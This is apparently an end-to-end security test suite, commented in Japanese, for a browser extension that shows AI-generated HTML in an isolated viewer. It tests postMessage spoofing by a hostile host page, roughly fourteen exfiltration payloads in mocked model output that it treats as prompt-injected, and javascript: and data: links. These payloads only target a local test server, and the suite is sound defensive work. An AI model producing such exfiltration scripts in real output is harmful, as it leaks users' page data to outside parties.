// E2E: viewer の隔離（#4・#5）。ホストページの悪意あるスクリプトと、プロンプトインジェクションで書かされた生成物が、
// ページ由来のデータを外へ出したり、viewer に割り込んだりできないことを、実 Chromium で確かめる。
// 事前に: npm run build && npx playwright install chromium
//
// 検査は、攻撃を実際に試す形で書く。PAGEVIZ_DIST=<変更前のビルド> で、同じスイートを流すと、検出できる（失敗する）ことも確かめられる。
//   A. ホストページが、window.postMessage で viewer に割り込む（偽の接続の合図・偽の描画の依頼を、連打する）
//   B. 生成物のスクリプトが、ページを移動させて、データを URL に載せて外へ出そうとする（8 通り）
//   C. リンク（利用者本人のクリックだけが、親に伝わり、新しいタブで開く）
import { findViewerFrame, mockGemini, seedStorage, sendMessage, sleep, tabIdOf } from "./helpers/shared.mjs";
import { runSuite } from "./helpers/suite.mjs";

const ARTICLE = `<!doctype html><html lang="ja"><head><title>t</title></head><body><main><h1>見出し</h1><p>${"これは検証用の本文です。".repeat(30)}</p></main></body></html>`;

// サーバーが受けた、外への通信（/leak…）と、リンク先（/linked）への通信
const leaks = [];
const linked = [];
const serve = (req, res) => {
  if (req.url?.startsWith("/leak")) leaks.push(req.url);
  if (req.url?.startsWith("/linked")) linked.push(req.url);
  res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
  res.end(ARTICLE);
};

await runSuite("security", { serve, launch: { viewport: { width: 1280, height: 800 } } }, async ({ context, sw, id, check, url, origin }) => {
  await seedStorage(sw);
  const sender = await context.newPage();
  await sender.goto(`chrome-extension://${id}/popup.html`);
  const send = (msg) => sendMessage(sender, msg);

  const viewerOf = async (page) => {
    for (let i = 0; i < 80; i++) {
      const frame = findViewerFrame(page);
      if (frame) return frame;
      await sleep(50);
    }
    return null;
  };
  const open = async () => {
    const page = await context.newPage();
    await page.goto(url("/"));
    await page.bringToFront();
    return { page, tabId: await tabIdOf(sw, `${origin}/*`) };
  };
  const restore = async (page, tabId) => {
    await send({ type: "RESTORE", tabId });
    await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).catch(() => {});
  };

  // ---------- A. ホストページが、viewer に割り込む ----------
  {
    await mockGemini(sw, `<!doctype html><html><head><title>t</title></head><body><h1 id="real">本物の結果</h1></body></html>`);
    const { page, tabId } = await open();
    // ホストページの main world で動く、悪意あるスクリプト（ページ自身のスクリプトと同じ権限）。
    await page.evaluate(() => {
      window.__seen = []; // window に届いた message
      window.__got = []; // 自分が作ったポートに届いた message
      window.addEventListener("message", (e) => window.__seen.push(e.data && e.data.type));
      // 数ミリ秒おきに、すべての子フレームへ、偽の接続の合図（トークンを知らない）と、偽の描画の依頼を送り続ける。
      // window.frames は、closed Shadow DOM の中の iframe も数える。
      window.__attack = setInterval(() => {
        for (let i = 0; i < window.frames.length; i++) {
          const channel = new MessageChannel();
          channel.port1.onmessage = (e) => window.__got.push(e.data && e.data.type);
          try { window.frames[i].postMessage({ type: "PAGEVIZ_VIEWER_INIT", token: "0".repeat(32) }, "*", [channel.port2]); } catch {}
          try { window.frames[i].postMessage({ type: "PAGEVIZ_VIEWER_RENDER", html: "<h1 id='pwned'>PWNED</h1>", animate: false }, "*"); } catch {}
        }
      }, 1);
    });

    const started = await send({ type: "START", tabId });
    check("A: 割り込みを受け続けても、START は done になる", started.status === "done", JSON.stringify(started));
    await sleep(600);
    const viewer = await viewerOf(page);
    check("A: viewer フレームが存在する", !!viewer);
    if (viewer) {
      const body = await viewer.evaluate(() => ({ real: !!document.getElementById("real"), pwned: !!document.getElementById("pwned") }));
      check("A: 本物の結果が表示される", body.real, JSON.stringify(body));
      check("A: ホストページが送った偽の描画の依頼は、表示されない", !body.pwned, JSON.stringify(body));
      // viewer は、殻（shell.html）の子フレーム。親（殻）の CSP が、viewer の移動を検査する。
      check("A: viewer は、殻の子フレームとして開かれている", /^chrome-extension:\/\/[^/]+\/shell\.html/.test(viewer.parentFrame()?.url() ?? ""), viewer.parentFrame()?.url().split("#")[0]);
    }
    const seen = await page.evaluate(() => ({ seen: window.__seen, got: window.__got }));
    check("A: ホストページの window に、viewer からの準備完了（VIEWER_READY）が届かない", !seen.seen.includes("PAGEVIZ_VIEWER_READY"), JSON.stringify(seen.seen));
    check("A: ホストページが作ったポートに、viewer からの応答が届かない（トークンを知らないと、接続できない）", seen.got.length === 0, JSON.stringify(seen.got));
    const location = await page.evaluate(() => {
      try { return `読めた: ${window.frames[0].location.href}`; } catch (e) { return `blocked: ${e.name}`; }
    });
    check("A: ホストページは、viewer の URL（トークン入り）を読めない", location.startsWith("blocked:"), location);
    await page.evaluate(() => clearInterval(window.__attack));
    await restore(page, tabId);
    await page.close();
  }

  // ---------- B. 生成物のスクリプトが、外へ移動してデータを出そうとする ----------
  {
    leaks.length = 0;
    const L = `${origin}/leak`;
    // プロンプトインジェクションで、モデルに書かされた、とみなす生成物。ページ由来のデータ（secret）を、URL に載せて、外へ出す。
    await mockGemini(sw, `<!doctype html><html><head><title>t</title><meta http-equiv="refresh" content="0;url=${L}8?d=secret"></head><body>
<h1 id="real">結果</h1>
<form id="f" action="${L}4" method="get"><input name="d" value="secret"></form>
<script>
const L = ${JSON.stringify(L)};
const attempts = [
  () => { location.href = L + "1?d=secret"; },
  () => { window.open(L + "2?d=secret"); },
  () => { top.location = L + "3?d=secret"; },
  () => { document.getElementById("f").submit(); },
  () => { const a = document.createElement("a"); a.href = L + "5?d=secret"; document.body.append(a); a.click(); },
  () => { location.replace(L + "6?d=secret"); },
  () => { location.assign(L + "7?d=secret"); },
  () => { window.open(L + "9?d=secret", "_self"); },
  () => { parent.location = L + "10?d=secret"; },
  () => { const f = document.createElement("iframe"); f.src = L + "11?d=secret"; document.body.append(f); },
  () => { fetch(L + "12?d=secret").catch(() => {}); },
  () => { new Image().src = L + "13?d=secret"; },
  () => { navigator.sendBeacon && navigator.sendBeacon(L + "14?d=secret", "x"); },
];
for (const attempt of attempts) { try { attempt(); } catch (e) {} }
setTimeout(() => { for (const attempt of attempts) { try { attempt(); } catch (e) {} } }, 400);
</script></body></html>`);
    const { page, tabId } = await open();
    const started = await send({ type: "START", tabId });
    check("B: START は done になる", started.status === "done", JSON.stringify(started));
    await sleep(1800); // 遅れて動く試み（400ms 後）と、要求が届くのを待つ
    check("B: 外への通信（location 3 通り・window.open 2 通り・top／parent.location・フォーム・meta refresh・a.click・iframe・fetch・画像・sendBeacon の、14 通り）が、1 件も出ない", leaks.length === 0, `届いた: ${JSON.stringify(leaks)}`);
    // 移動は、ブラウザが拒否する。フレームは、外部のページには置き換わらない（拒否されたとき、ブロックのエラーページになることもある）。
    const frameUrls = page.frames().filter((f) => f !== page.mainFrame()).map((f) => f.url().split("#")[0].replace(/^chrome-extension:\/\/[a-z]+/, "chrome-extension://<id>"));
    console.log("INFO  攻撃の後の、子フレームの URL:", JSON.stringify(frameUrls));
    check("B: どのフレームも、外部の http(s) ページに置き換わっていない（フィッシング表示にならない）", frameUrls.every((u) => !u.startsWith("http")), JSON.stringify(frameUrls));
    check("B: 新しいタブ（ポップアップ）も、開かれない", context.pages().filter((p) => p.url().includes("/leak")).length === 0);
    check("B: オーバーレイが残っている（フィッシング用の別ページに、置き換えられていない）", await page.evaluate(() => !!document.getElementById("pageviz-root")));
    await restore(page, tabId);
    await page.close();
  }

  // ---------- C. リンク ----------
  {
    linked.length = 0;
    const target = `${origin}/linked`;
    await mockGemini(sw, `<!doctype html><html><head><title>t</title></head><body>
<h1>リンク</h1>
<p><a id="ok" href="${target}">外部のリンク</a></p>
<p><a id="js" href="javascript:document.title='pwned'">javascript</a></p>
<p><a id="rel" href="next.html">相対</a></p>
<p><a id="data" href="data:text/html,hello">data</a></p>
<script>
// スクリプトが起こしたクリックは、親に伝わらない
setTimeout(() => document.getElementById("ok").click(), 500);
</script></body></html>`);
    const { page, tabId } = await open();
    await send({ type: "START", tabId });
    const viewer = await viewerOf(page);
    await sleep(1200); // スクリプトのクリック（500ms 後）が起きる・伝わらないことを見届ける
    check("C: スクリプトが起こしたクリックでは、リンク先が開かれない", linked.length === 0 && context.pages().length === 3, `linked=${linked.length} pages=${context.pages().length}`);

    if (viewer) {
      const popup =context.waitForEvent("page", { timeout: 4000 }).then((p) => p, () => null);
      await viewer.click("#ok");
      const opened = await popup;
      check("C: 利用者本人のクリックで、http のリンクは、新しいタブで開く", !!opened);
      if (opened) {
        await opened.waitForLoadState("domcontentloaded").catch(() => {});
        check("C: 開いたタブの URL は、リンク先", opened.url().startsWith(target), opened.url());
        await opened.close();
      }
      for (const [sel, name] of [["#js", "javascript:"], ["#rel", "相対"], ["#data", "data:"]]) {
        const before = context.pages().length;
        await viewer.click(sel);
        await sleep(600);
        check(`C: ${name} のリンクは、押しても、何も開かない`, context.pages().length === before, `pages ${before} → ${context.pages().length}`);
      }
      const still = await viewer.evaluate(() => ({ title: document.title, url: location.protocol }));
      check("C: viewer は、リンクを押しても、移動せず、javascript: も実行されない", still.title !== "pwned" && still.url === "chrome-extension:", JSON.stringify(still));
    }
    await restore(page, tabId);
    await page.close();
  }
});
